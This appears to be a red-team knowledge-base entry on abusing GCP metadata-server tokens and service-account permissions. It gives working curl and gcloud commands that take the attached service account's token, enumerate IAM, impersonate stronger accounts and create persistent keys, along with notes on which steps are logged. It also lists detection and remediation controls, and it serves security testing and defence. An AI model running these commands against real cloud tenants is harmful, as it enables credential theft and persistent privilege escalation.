---
id: CLOUD-GCP-SA-METADATA-ABUSE
title: "GCP Service Account & Metadata Token Abuse"
category: cloud
attack: ["T1552.005", "T1078.004", "T1098.001"]
platforms: ["cloud"]
tags: ["gcp", "metadata", "service-account", "privesc"]
tools: ["gcloud", "curl", "gcp_scanner"]
risk: medium
---
# GCP Service Account & Metadata Token Abuse

> **ATT&CK:** T1552.005, T1078.004, T1098.001 · **Category:** Cloud · **Platforms:** cloud · **OPSEC risk:** medium

## Overview

On a compromised Google Compute Engine instance (or GKE node/pod reachable to the metadata server), the metadata endpoint at metadata.google.internal issues OAuth access tokens for the attached service account with no secret. With that token you enumerate projects and IAM, then look for privilege-escalation primitives such as iam.serviceAccounts.getAccessToken / actAs (impersonate a stronger SA), iam.serviceAccountKeys.create (mint a persistent key), or setIamPolicy. Default SAs with the broad cloud-platform scope are a frequent win.

## Commands

```bash
# Identify the service account attached to the instance
curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email'
# List the OAuth scopes granted to the SA token (look for cloud-platform)
curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes'
# Retrieve the SA OAuth access token
TOKEN=$(curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token' | jq -r .access_token)
# Enumerate the projects the service account can see
curl -s -H "Authorization: Bearer $TOKEN" 'https://cloudresourcemanager.googleapis.com/v1/projects'
# Review active credentials and project IAM bindings for privesc paths
gcloud auth list && gcloud projects get-iam-policy <PROJECT>
# Impersonate a higher-privileged SA via iam.serviceAccounts.getAccessToken
gcloud auth print-access-token --impersonate-service-account=<SA_EMAIL>
# Mint a persistent JSON key for a SA you control (iam.serviceAccountKeys.create)
gcloud iam service-accounts keys create key.json --iam-account=<SA_EMAIL>
```

## Detection & OPSEC

The metadata token fetch is local and NOT recorded in the tenant's logs, so credential acquisition is quiet. Everything done with the token hits Cloud Audit Logs: Admin Activity logs (always on, non-configurable) capture setIamPolicy, serviceAccountKeys.create and GenerateAccessToken (impersonation), while Data Access logs (off by default for most services) capture reads. Creating a service-account key and SA impersonation are high-signal events that Security Command Center Event Threat Detection specifically flags (e.g. new/anomalous service-account key creation, impersonation, and anomalous IAM grants). Project/IAM enumeration is lower-signal unless Data Access logging is enabled. Medium risk: enumeration is quiet, key creation and impersonation are loud and commonly alerted.

## Remediation

Do not attach the default Compute Engine SA, and never use the broad cloud-platform scope — attach a least-privilege, workload-specific service account. Use GKE Workload Identity instead of node SAs and enable metadata concealment / block legacy metadata endpoints. Disable or constrain service-account key creation with the iam.disableServiceAccountKeyCreation org policy (prefer short-lived tokens / impersonation with tight grants), and lock down iam.serviceAccounts.actAs and getAccessToken. Enable Data Access audit logs on sensitive services, turn on Security Command Center Event Threat Detection, and alert on serviceAccountKeys.create, GenerateAccessToken and setIamPolicy changes.

## References

- https://attack.mitre.org/techniques/T1552/005/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/index.html
- https://cloud.google.com/compute/docs/metadata/overview

